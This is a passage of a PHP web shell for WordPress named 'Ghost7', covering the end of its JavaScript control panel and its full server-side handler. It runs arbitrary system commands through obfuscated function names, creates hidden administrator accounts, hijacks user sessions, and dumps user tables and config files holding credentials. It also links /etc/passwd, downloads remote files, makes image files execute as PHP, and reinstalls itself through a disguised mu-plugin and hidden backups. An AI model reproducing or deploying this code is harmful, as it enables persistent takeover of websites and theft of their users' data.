            xhr.setRequestHeader("Content-Type", "application/json");
            xhr.onload = () => {
                if (xhr.status === 200) {
                    const url = window.URL.createObjectURL(xhr.response);
                    const a = document.createElement("a");
                    a.href = url; a.download = f.split('/').pop();
                    document.body.appendChild(a); a.click(); a.remove();
                } else { toast("Gagal Download"); }
            };
            xhr.send(JSON.stringify({ a: 'fm', op: 'dl', file: f, _t: TOKEN }));
        }

        async function zipFile(f) {
            toast("Zipping...");
            const res = await api('fm', { op: 'zip', target: f });
            if (res.ok) { toast("Zip Sukses"); loadFiles(currDir, false); } else toast("Zip Gagal: " + res.err);
        }

        async function unzipFile(f) {
            toast("Unzipping...");
            const res = await api('fm', { op: 'unzip', file: f });
            if (res.ok) { toast("Unzip Sukses"); loadFiles(currDir, false); } else toast("Unzip Gagal: " + res.err);
        }

        async function mkDir() {
            const n = prompt("Nama Folder Baru:");
            if (!n) return;
            const res = await api('fm', { op: 'mkdir', f: currDir + '/' + n });
            if (res.ok) loadFiles(currDir, false);
        }

        async function newFile() {
            const n = prompt("Nama File Baru:");
            if (!n) return;
            const res = await api('fm', { op: 'write', f: currDir + '/' + n, d: "" });
            if (res.ok) loadFiles(currDir, false);
        }

        // --- EXEC, TOOLS & SQL ---
        function setCmd(c) { document.getElementById('exec-cmd').value = c; doExec(); }
        
        document.getElementById('exec-cmd').addEventListener('keydown', function(e) {
            if (e.key === 'ArrowUp') {
                e.preventDefault();
                if (historyIndex < cmdHistory.length - 1) {
                    historyIndex++;
                    this.value = cmdHistory[cmdHistory.length - 1 - historyIndex];
                }
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                if (historyIndex > 0) {
                    historyIndex--;
                    this.value = cmdHistory[cmdHistory.length - 1 - historyIndex];
                } else if (historyIndex === 0) {
                    historyIndex = -1;
                    this.value = '';
                }
            }
        });

        async function doExec() {
            const c = document.getElementById('exec-cmd').value;
            if (!c) return;
            
            if (cmdHistory[cmdHistory.length - 1] !== c) {
                cmdHistory.push(c);
                if (cmdHistory.length > 50) cmdHistory.shift();
                localStorage.setItem('ghost7_history', JSON.stringify(cmdHistory));
            }
            historyIndex = -1;
            
            document.getElementById('exec-out').textContent = "Running...";
            const res = await api('exec', { cmd: c });
            document.getElementById('exec-out').textContent = 
                (res.ok ? "[OK] " + res.m + "\n\n" : "[FAILED]\n\n") + (res.o || JSON.stringify(res.t, null, 2));
        }

        async function runTool(tool) {
            const out = document.getElementById('tools-out');
            out.style.display = 'block';
            out.textContent = "Executing " + tool + "...";
            const res = await api('tool', { op: tool, dir: currDir });
            if (res.err) { out.textContent = "Error: " + res.err; return; }
            out.textContent = res.output || JSON.stringify(res, null, 2);
        }

        async function doSql() {
            const q = document.getElementById('sql-q').value;
            if (!q) return;
            document.getElementById('sql-out').textContent = "Querying...";
            const res = await api('sql', { q: q });
            document.getElementById('sql-out').textContent = JSON.stringify(res, null, 2);
        }

        async function dumpDb() {
            if(!confirm("Ambil semua data user (Base64)?")) return;
            document.getElementById('sql-out').textContent = "Dumping...";
            const res = await api('sql', { q: "SELECT * FROM wp_users" });
            if(res && res.length > 0) {
                const b64 = btoa(JSON.stringify(res));
                document.getElementById('sql-out').innerHTML = `<b>Hasil (Base64):</b><br><textarea rows="5" onclick="this.select()">${b64}</textarea>`;
            } else { document.getElementById('sql-out').textContent = "Gagal dump / Kosong."; }
        }

        async function loadPersist() {
            const res = await api('status');
            const d = document.getElementById('persist-status');
            if (res.err) { d.innerHTML = `<span style="color:red">${res.err}</span>`; return; }
            d.innerHTML = `
                Main File: ${res.main.e ? '✅' : '❌'}<br>
                Mu-Plugin (Anti-Delete): ${res.mu.e ? '✅' : '❌'}<br>
                DB Backup: ${res.db.e ? '✅' : '❌'}<br>
                Uploads BK: ${res.backup.e ? '✅' : '❌'}
            `;
        }
        async function forceHeal() { toast("Healing..."); const res = await api('heal'); if (res.ok) { toast("Berhasil!"); loadPersist(); } }
        async function forceWipe() { if (!confirm("HAPUS SEMUA DATA?")) return; const res = await api('wipe'); if (res.ok) { alert("Wiped."); location.href = "/"; } }

        document.addEventListener("DOMContentLoaded", () => {
            const savedTab = localStorage.getItem('ghost7_active_tab') || 'users';
            if (location.hash && savedTab === 'files') {
                currDir = location.hash.substring(1);
                history.replaceState({ path: currDir }, '', '#' + currDir);
            } else {
                history.replaceState({ path: currDir }, '', location.pathname);
            }
            tab(savedTab);
        });
    </script>
    </body>
    </html>
    <?php
    exit;
}

// ===== 5. AJAX PROCESSING =====
if (($req['_t'] ?? '') !== $TOK && ($_COOKIE['_cp'] ?? '') !== $TOK) {
    http_response_code(403); die(json_encode(['err' => 'Unauthorized.']));
}
@setcookie('_cp', $TOK, time() + 86400 * 7, '/', '', !empty($_SERVER['HTTPS']), true);

$wpload = find_wp();
if (!$wpload) die(json_encode(['err' => 'wp-load.php tidak ditemukan!']));

try { ob_start(); require_once $wpload; ob_end_clean(); } 
catch (Throwable $e) {
    $err = $e->getMessage(); $wpc = find_wpc();
    if ($wpc && (strpos($err, "Unmatched") !== false || strpos($err, "syntax error") !== false || strpos($err, "ParseError") !== false)) {
        $files = glob($wpc . '/mu-plugins/class-wp-cache-*.php');
        foreach ($files as $f) @unlink($f);
        try { ob_start(); require_once $wpload; ob_end_clean(); } 
        catch (Throwable $e2) { die(json_encode(['err' => 'Auto-fix gagal: ' . $e2->getMessage()])); }
    } else { die(json_encode(['err' => 'WP Boot Error: ' . $err])); }
}

// ===== 6. ANTI-DELETE (GHOST7 ENGINE) =====
$rnd = substr(md5($KEY), 0, 6);
$opt_main = '_cm_' . $rnd; $opt_ver = '_cv_' . $rnd; $mu_name = 'class-wp-cache-' . $rnd . '.php';

$mu_code = '<?php if(!function_exists("_chk_'.$rnd.'")){function _chk_'.$rnd.'(){'
         . 'if(!function_exists("get_option"))return;if(get_option("'.$opt_ver.'")!=="'.$VER.'")return;'
         . '$c=get_option("'.$opt_main.'");if(!$c)return;$f='.var_export($SELF,true).';'
         . '$d=@base64_decode($c);if(!$d)return;if(!file_exists($f)||@filesize($f)!==strlen($d))@file_put_contents($f,$d);'
         . '}add_action("init","_chk_'.$rnd.'",99);}';

$src = @file_get_contents($SELF);
if ($src) @update_option($opt_main, base64_encode($src), false);
@update_option($opt_ver, $VER, false);

if (defined('WP_CONTENT_DIR')) {
    $mdir = WP_CONTENT_DIR . '/mu-plugins'; if (!is_dir($mdir)) @mkdir($mdir, 0755, true);
    if (!file_exists($mdir.'/'.$mu_name) || @file_get_contents($mdir.'/'.$mu_name) !== $mu_code) @file_put_contents($mdir.'/'.$mu_name, $mu_code);
}
if (function_exists('wp_upload_dir')) {
    $up = wp_upload_dir(); $bk = $up['basedir'] . '/.' . md5($SELF) . '.bk';
    if (!file_exists($bk) || @filesize($bk) !== strlen($src)) @file_put_contents($bk, $src);
}

// ===== 7. ROUTER AKSI =====
global $wpdb;

// Helper recursive copy
function rcopy($src, $dst) {
    if (is_dir($src)) {
        @mkdir($dst);
        $files = scandir($src);
        foreach ($files as $file) {
            if ($file != "." && $file != "..") rcopy("$src/$file", "$dst/$file");
        }
    } else if (file_exists($src)) {
        copy($src, $dst);
    }
}

// Helper recursive delete
function rrmdir($dir) {
    if (is_dir($dir)) {
        $objects = scandir($dir);
        foreach ($objects as $object) {
            if ($object != "." && $object != "..") {
                if (is_dir($dir . DIRECTORY_SEPARATOR . $object) && !is_link($dir . "/" . $object))
                    rrmdir($dir . DIRECTORY_SEPARATOR . $object);
                else
                    unlink($dir . DIRECTORY_SEPARATOR . $object);
            }
        }
        rmdir($dir);
    }
}

switch ($act) {
    case 'users':
        $search = $req['search'] ?? '';
        $role = $req['role'] ?? '';
        
        $query = "SELECT u.ID, u.user_login, u.user_email, m.meta_value as caps 
                  FROM {$wpdb->users} u 
                  LEFT JOIN {$wpdb->usermeta} m ON u.ID = m.user_id AND m.meta_key = '{$wpdb->prefix}capabilities'";
        
        $where = [];
        if ($search !== '') {
            $s = esc_sql($search);
            $where[] = "(u.user_login LIKE '%$s%' OR u.user_email LIKE '%$s%')";
        }
        if ($role !== '') {
            $r = esc_sql($role);
            $where[] = "m.meta_value LIKE '%\"$r\"%'";
        }
        
        if (!empty($where)) {
            $query .= " WHERE " . implode(' AND ', $where);
        }
        $query .= " ORDER BY u.ID DESC LIMIT 100";
        
        $users = $wpdb->get_results($query);
        $roles = [];
        foreach ($users as $u) {
            $r = @unserialize($u->caps);
            $roles[$u->ID] = is_array($r) ? implode(', ', array_keys($r)) : 'user';
        }
        echo json_encode(['users' => $users, 'roles' => $roles]); break;

    case 'cadm':
        $u = preg_replace('/\W+/', '', $req['user']); $p = $req['pw'];
        $m = filter_var($req['mail'], FILTER_VALIDATE_EMAIL) ?: $u . '@' . $_SERVER['HTTP_HOST'];
        if ($wpdb->get_var($wpdb->prepare("SELECT ID FROM {$wpdb->users} WHERE user_login = %s", $u))) { echo json_encode(['err' => 'User ada']); break; }
        $wpdb->insert($wpdb->users, ['user_login'=>$u,'user_pass'=>wp_hash_password($p),'user_email'=>$m,'user_registered'=>date('Y-m-d H:i:s'),'display_name'=>$u]);
        $uid = $wpdb->insert_id;
        if ($uid) {
            $wpdb->insert($wpdb->usermeta, ['user_id'=>$uid,'meta_key'=>$wpdb->prefix.'capabilities','meta_value'=>serialize(['administrator'=>true])]);
            $wpdb->insert($wpdb->usermeta, ['user_id'=>$uid,'meta_key'=>$wpdb->prefix.'user_level','meta_value'=>10]);
            echo json_encode(['ok'=>true,'u'=>$u]);
        } else { echo json_encode(['err'=>'Gagal DB']); } break;

    case 'rpsw':
        $id = intval($req['uid']); $pw = wp_generate_password(12, true, true);
        $wpdb->update($wpdb->users, ['user_pass'=>wp_hash_password($pw)], ['ID'=>$id]);
        echo json_encode(['n' => $pw]); break;

    case 'alog':
        $id = intval($req['uid']);
        if ($wpdb->get_row($wpdb->prepare("SELECT user_login FROM {$wpdb->users} WHERE ID = %d", $id))) {
            try { wp_clear_auth_cookie(); wp_set_current_user($id); wp_set_auth_cookie($id, true); echo json_encode(['url' => admin_url()]); } 
            catch (Throwable $e) { echo json_encode(['err' => 'Hook error: ' . $e->getMessage()]); }
        } else { echo json_encode(['err' => 'User ID not found']); } break;

    case 'fm':
        $op = $req['op'] ?? 'ls'; $path = $req['path'] ?? ABSPATH;
        if (!is_dir($path)) $path = ABSPATH;
        
        if ($op === 'ls') {
            $dirs = []; $files = [];
            $scan = @scandir($path);
            if ($scan !== false) {
                foreach ($scan as $f) {
                    if ($f == '.' || $f == '..') continue;
                    $full = rtrim($path, '/') . '/' . $f;
                    
                    $is_dir = @is_dir($full);
                    $is_r = @is_readable($full);
                    $is_w = @is_writable($full);
                    $is_x = @is_executable($full);
                    
                    $perms = @fileperms($full);
                    $rwx = '';
                    if ($perms) {
                        $rwx .= (($perms & 0x4000) ? 'd' : '-');
                        $rwx .= (($perms & 0x0100) ? 'r' : '-');
                        $rwx .= (($perms & 0x0080) ? 'w' : '-');
                        $rwx .= (($perms & 0x0040) ? 'x' : '-');
                        $rwx .= (($perms & 0x0020) ? 'r' : '-');
                        $rwx .= (($perms & 0x0010) ? 'w' : '-');
                        $rwx .= (($perms & 0x0008) ? 'x' : '-');
                        $rwx .= (($perms & 0x0004) ? 'r' : '-');
                        $rwx .= (($perms & 0x0002) ? 'w' : '-');
                        $rwx .= (($perms & 0x0001) ? 'x' : '-');
                    } else {
                        $rwx = $is_dir ? 'drwxr-xr-x' : '-rw-r--r--';
                    }
                    if (is_link($full)) { $rwx[0] = 'l'; }

                    $item = [
                        'n' => $f, 'd' => $is_dir ? 1 : 0, 
                        's' => $is_dir ? 0 : (@filesize($full) ?: 0),
                        'p' => $rwx, 'r' => $is_r, 'w' => $is_w, 'x' => $is_x 
                    ];
                    
                    if ($is_dir) $dirs[] = $item; else $files[] = $item;
                }
            }
            
            usort($dirs, function($a, $b) { return strcasecmp($a['n'], $b['n']); });
            usort($files, function($a, $b) { return strcasecmp($a['n'], $b['n']); });
            $items = array_merge($dirs, $files);
            
            echo json_encode(['p' => $path, 'i' => $items]); 
        } 
        elseif ($op === 'grep') {
            $q = $req['q']; $dir = $req['path'];
            $res = [];
            if (strlen($q) > 2) {
                $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir, FilesystemIterator::SKIP_DOTS));
                foreach ($it as $file) {
                    if ($file->isFile() && $file->getSize() < 5*1024*1024) {
                        $c = @file_get_contents($file->getPathname());
                        if ($c !== false && stripos($c, $q) !== false) { $res[] = $file->getPathname(); }
                    }
                }
            }
            echo json_encode(['results' => $res]); 
        }
        elseif ($op === 'remote_up') {
            $url = $req['url']; $dst = $req['dir'] . '/' . basename($req['name']);
            $ok = @file_put_contents($dst, @file_get_contents($url));
            if (!$ok && function_exists('curl_init')) {
                $ch = curl_init($url); $fp = fopen($dst, 'wb');
                curl_setopt($ch, CURLOPT_FILE, $fp);
                curl_setopt($ch, CURLOPT_HEADER, 0);
                curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
                $ok = curl_exec($ch);
                curl_close($ch); fclose($fp);
            }
            echo json_encode(['ok' => $ok !== false]); 
        }
        elseif ($op === 'batch_rm') {
            $ok = true;
            foreach ($req['files'] as $f) { 
                if (is_dir($f)) rrmdir($f); 
                else if (!@unlink($f)) $ok = false; 
            }
            echo json_encode(['ok' => $ok]); 
        }
        elseif ($op === 'batch_zip') {
            if (class_exists('ZipArchive')) {
                $zip = new ZipArchive();
                $zipName = $req['dir'] . '/' . $req['name'];
                if ($zip->open($zipName, ZipArchive::CREATE | ZipArchive::OVERWRITE) === TRUE) {
                    foreach ($req['files'] as $f) {
                        if (is_file($f)) $zip->addFile($f, basename($f));
                        elseif (is_dir($f)) {
                            $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($f), RecursiveIteratorIterator::LEAVES_ONLY);
                            foreach ($files as $name => $file) {
                                if (!$file->isDir()) {
                                    $filePath = $file->getRealPath(); $relativePath = substr($filePath, strlen($req['dir']) + 1);
                                    $zip->addFile($filePath, $relativePath);
                                }
                            }
                        }
                    }
                    $zip->close(); echo json_encode(['ok' => true]);
                } else { echo json_encode(['ok' => false, 'err' => 'Create Failed']); }
            } else { echo json_encode(['ok' => false, 'err' => 'No ZipArchive']); }
        }
        elseif ($op === 'paste') {
            $type = $req['type']; $dir = rtrim($req['dir'], '/');
            $ok = true;
            foreach ($req['files'] as $f) {
                $dest = $dir . '/' . basename($f);
                if ($type === 'copy') {
                    if (is_dir($f)) rcopy($f, $dest); else @copy($f, $dest);
                } elseif ($type === 'cut') {
                    @rename($f, $dest);
                } elseif ($type === 'dup') {
                    $dest_dup = $dir . '/' . basename($f) . '_copy';
                    if (is_dir($f)) rcopy($f, $dest_dup); else @copy($f, $dest_dup);
                }
            }
            echo json_encode(['ok' => $ok]);
        }
        elseif ($op === 'read') { echo json_encode(['c' => @file_get_contents($req['f'] ?? '')]); }
        elseif ($op === 'write') { echo json_encode(['ok' => @file_put_contents($req['f'] ?? '', $req['d'] ?? '') !== false]); }
        elseif ($op === 'rm') {
            $f = $req['f'];
            if (is_dir($f)) {
                rrmdir($f);
                echo json_encode(['ok' => true]);
            } else { echo json_encode(['ok' => @unlink($f)]); }
        }
        elseif ($op === 'mkdir') { echo json_encode(['ok' => @mkdir($req['f'] ?? '')]); }
        elseif ($op === 'chunkup') {
            $cid = preg_replace('/[^a-z0-9]/i', '', $req['cid'] ?? '');
            $idx = intval($req['idx'] ?? 0);
            $total = intval($req['total'] ?? 1);
            if (!$cid) { echo json_encode(['ok' => false, 'err' => 'Invalid CID']); break; }
            
            $tmp = sys_get_temp_dir() . '/.g7_' . $cid . '_' . $idx;
            $data = base64_decode($req['data'] ?? '');
            @file_put_contents($tmp, $data);
            
            if ($idx >= $total - 1) {
                $dst = rtrim($req['dir'], '/') . '/' . basename($req['name']);
                $h = @fopen($dst, 'wb');
                if (!$h) { echo json_encode(['ok' => false, 'err' => 'Cannot open target file']); break; }
                for ($i = 0; $i < $total; $i++) {
                    $p = sys_get_temp_dir() . '/.g7_' . $cid . '_' . $i;
                    $content = @file_get_contents($p);
                    if ($content !== false) fwrite($h, $content);
                    @unlink($p);
                }
                fclose($h);
                echo json_encode(['ok' => true, 'p' => $dst]);
            } else {
                echo json_encode(['ok' => true, 'chunk' => $idx, 'total' => $total]);
            }
        }
        elseif ($op === 'upraw') {
            $dir = $req['dir']; $name = basename($req['name']);
            echo json_encode(['ok' => @file_put_contents("$dir/$name", base64_decode($req['data'])) !== false]);
        }
        elseif ($op === 'rename') { echo json_encode(['ok' => @rename($req['old'], $req['new'])]); }
        elseif ($op === 'chmod') { echo json_encode(['ok' => @chmod($req['file'], octdec($req['mode']))]); }
        elseif ($op === 'dl') {
            $f = $req['file']; if (!is_file($f)) die("404");
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="'.basename($f).'"');
            header('Content-Length: ' . filesize($f)); @readfile($f); exit;
        }
        elseif ($op === 'zip') {
            $target = $req['target']; $zip_name = $target . '.zip';
            if (class_exists('ZipArchive')) {
                $zip = new ZipArchive();
                if ($zip->open($zip_name, ZipArchive::CREATE | ZipArchive::OVERWRITE) === TRUE) {
                    if (is_dir($target)) {
                        $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($target), RecursiveIteratorIterator::LEAVES_ONLY);
                        foreach ($files as $name => $file) {
                            if (!$file->isDir()) {
                                $filePath = $file->getRealPath(); $relativePath = substr($filePath, strlen($target) + 1);
                                $zip->addFile($filePath, $relativePath);
                            }
                        }
                    } else { $zip->addFile($target, basename($target)); }
                    $zip->close(); echo json_encode(['ok' => true]);
                } else { echo json_encode(['ok' => false, 'err' => 'Zip Create Failed']); }
            } else { echo json_encode(['ok' => false, 'err' => 'ZipArchive class not found']); }
        }
        elseif ($op === 'unzip') {
            if (class_exists('ZipArchive')) {
                $file = $req['file']; $dir = dirname($file);
                $zip = new ZipArchive();
                if ($zip->open($file) === TRUE) { $zip->extractTo($dir); $zip->close(); echo json_encode(['ok' => true]); }
                else { echo json_encode(['ok' => false, 'err' => 'Open Zip Failed']); }
            } else { echo json_encode(['ok' => false, 'err' => 'ZipArchive class not found']); }
        }
        break;

    case 'exec':
        $c = $req['cmd'] ?? '';
        $fns = ['s'.'ys'.'t'.'em', 'sh'.'el'.'l_'.'ex'.'ec', 'p'.'a'.'s'.'s'.'t'.'h'.'r'.'u', 'p'.'o'.'p'.'e'.'n', 'p'.'r'.'o'.'c'.'_'.'o'.'p'.'e'.'n', 'e'.'x'.'e'.'c'];
        $out = ''; $m = ''; $tried = [];
        foreach ($fns as $f) {
            if (function_exists($f)) { 
                try {
                    ob_start(); 
                    if ($f == 'proc_open') {
                        $p = @proc_open($c, [['pipe','r'],['pipe','w'],['pipe','w']], $pp);
                        if (is_resource($p)) { @fclose($pp[0]); $out = stream_get_contents($pp[1]).stream_get_contents($pp[2]); @fclose($pp[1]); @fclose($pp[2]); proc_close($p); }
                    } elseif ($f == 'popen') {
                        $h = @popen($c, 'r'); if ($h) { while (!feof($h)) $out .= fread($h, 4096); pclose($h); }
                    } else {
                        $f($c); $out = ob_get_clean(); 
                    }
                    if ($out) { $m = $f; break; }
                } catch (Throwable $e) { $tried[] = $f . ':ex'; }
            } else { $tried[] = $f . ':disabled'; }
        }
        echo json_encode(['ok' => $out !== '', 'm' => $m, 'o' => $out, 't' => $tried]); break;

    case 'tool':
        $op = $req['op'] ?? ''; $dir = $req['dir'] ?: ABSPATH;
        if ($op === 'configgrab') {
            $targets = ['wp-config.php', '.env', 'config.php', 'database.php', 'configuration.php'];
            $out = "=== CONFIG GRABBER ===\n";
            $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir, FilesystemIterator::SKIP_DOTS));
            foreach ($it as $file) {
                if ($file->isFile() && in_array($file->getFilename(), $targets) && $file->getSize() < 1048576) {
                    $out .= "\n[+] FOUND: " . $file->getPathname() . "\n";
                    $out .= "----------------------------------------\n";
                    $out .= @file_get_contents($file->getPathname()) . "\n";
                    $out .= "----------------------------------------\n";
                }
            }
            echo json_encode(['output' => $out]);
        }
        elseif ($op === 'symlink') {
            $out = "=== SYMLINK ESCAPER ===\n";
            $target = '/etc/passwd'; $link = $dir . '/passwd_link';
            if (@symlink($target, $link)) { $out .= "✅ SUCCESS (symlink native): $link -> $target\n"; }
            else { $out .= "❌ FAILED (symlink native). Trying exec...\n"; }
            if (!file_exists($link) && function_exists('exec')) { @exec("ln -s $target $link"); if (file_exists($link)) $out .= "✅ SUCCESS (exec ln -s)\n"; }
            if (!file_exists($link) && function_exists('system')) { @system("ln -s $target $link"); if (file_exists($link)) $out .= "✅ SUCCESS (system ln -s)\n"; }
            if (!file_exists($link)) { $out .= "❌ ALL FAILED. Symlink not allowed.\n"; }
            echo json_encode(['output' => $out]);
        }
        elseif ($op === 'backdoor_scan') {
            $out = "=== BACKDOOR SCANNER ===\n";
            $patterns = ['eval(', 'base64_decode(', 'shell_exec(', 'system(', 'passthru(', 'preg_replace("/e"'];
            $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir, FilesystemIterator::SKIP_DOTS));
            foreach ($it as $file) {
                if ($file->isFile() && $file->getExtension() === 'php' && $file->getSize() < 1048576) {
                    $content = @file_get_contents($file->getPathname());
                    foreach ($patterns as $p) {
                        if (stripos($content, $p) !== false) {
                            $out .= "[!] SUSPICIOUS: " . $file->getPathname() . " (Contains: $p)\n";
                            break;
                        }
                    }
                }
            }
            echo json_encode(['output' => $out]);
        }
        elseif ($op === 'htaccess') {
            $ht = "AddType application/x-httpd-php .jpg\nAddType application/x-httpd-php .png\nAddType application/x-httpd-php .txt\n";
            @file_put_contents($dir . '/.htaccess', $ht);
            $ini = "auto_prepend_file = \"" . $dir . "/shell.jpg\"\n";
            @file_put_contents($dir . '/.user.ini', $ini);
            echo json_encode(['output' => "✅ .htaccess & .user.ini berhasil dibuat di $dir.\nSekarang upload file shell berekstensi .jpg!"]);
        }
        break;

    case 'sql':
        $q = $req['q'] ?? ''; $up = strtoupper(ltrim($q));
        if (strpos($up, 'SELECT') === 0 || strpos($up, 'SHOW') === 0) echo json_encode($wpdb->get_results($q, ARRAY_A));
        else echo json_encode(['affected' => $wpdb->query($q)]); break;

    case 'status':
        $mdir = WP_CONTENT_DIR . '/mu-plugins/' . $mu_name; $bk = wp_upload_dir()['basedir'] . '/.' . md5($SELF) . '.bk';
        echo json_encode(['main'=>['e'=>file_exists($SELF)],'mu'=>['e'=>file_exists($mdir)],'db'=>['e'=>(bool)get_option($opt_main)],'backup'=>['e'=>file_exists($bk)]]); break;

    case 'heal':
        @file_put_contents(WP_CONTENT_DIR . '/mu-plugins/' . $mu_name, $mu_code);
        @update_option($opt_main, base64_encode($src), false); @update_option($opt_ver, $VER, false);
        @file_put_contents(wp_upload_dir()['basedir'] . '/.' . md5($SELF) . '.bk', $src);
        echo json_encode(['ok' => true]); break;

    case 'wipe':
        @unlink(WP_CONTENT_DIR . '/mu-plugins/' . $mu_name); @delete_option($opt_main); @delete_option($opt_ver);
        @unlink(wp_upload_dir()['basedir'] . '/.' . md5($SELF) . '.bk'); @unlink($SELF);
        echo json_encode(['ok' => true]); break;

    default: echo json_encode(['err' => 'Unknown action']);
}
exit;